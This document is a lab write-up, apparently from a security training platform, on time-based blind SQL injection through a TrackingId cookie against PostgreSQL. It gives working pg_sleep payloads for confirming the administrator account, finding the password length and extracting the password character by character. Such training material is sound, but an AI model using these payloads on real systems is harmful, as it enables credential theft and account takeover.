# Blind SQL Injection with Time Delays and Information Retrieval

## 1. Lab Objective

This lab contains a **blind SQL injection** vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows or causes an error. However, since the query is executed synchronously, it is possible to trigger conditional time delays to infer information.

The database contains a different **table called users**, with columns called **username** and **password**. You need to exploit the blind SQL injection vulnerability to find out the password of the administrator user.

**Goal:** Exploit the blind SQL injection vulnerability to retrieve the administrator's password and log in as the administrator.

---

## 2. Understanding the Vulnerability

- **Injection type:** Blind SQLi.
- **Technique:** Time-based blind SQL injection.
- **Injection point:** `TrackingId` cookie.

### Initial approach

1. Identify the `TrackingId` cookie.
2. Determine the database type using time-based SQL injection.
3. Understand the original SQL query structure.
4. Use conditional expressions to test database conditions.
5. Observe response times to infer information.

---

## 3. Stage One: Checking Whether the Administrator Exists

Before extracting the password, we need to determine whether the administrator account exists in the `users` table.

### Payload

```sql
' || (
    SELECT CASE
        WHEN (username = 'administrator')
        THEN pg_sleep(2)
        ELSE pg_sleep(-1)
    END
    FROM users
)--;
```

---

## 4. Stage Two: Determining the Password Length

Once we establish that the administrator account exists, the next step is to determine the password length.


### Payload

```sql
' || (
    SELECT CASE
        WHEN (
            username = 'administrator'
            AND LENGTH(password) = 20
        )
        THEN pg_sleep(2)
        ELSE pg_sleep(-1)
    END
    FROM users
)--;
```

---

## 5. Stage Three: Extracting the Password Character by Character

Now that we know the password length, we can retrieve its individual characters.


### Payload

```sql
' || (
    SELECT CASE
        WHEN (
            username = 'administrator'
            AND SUBSTRING(password, 1, 1) = 'a'
        )
        THEN pg_sleep(2)
        ELSE pg_sleep(-1)
    END
    FROM users
)--;
```
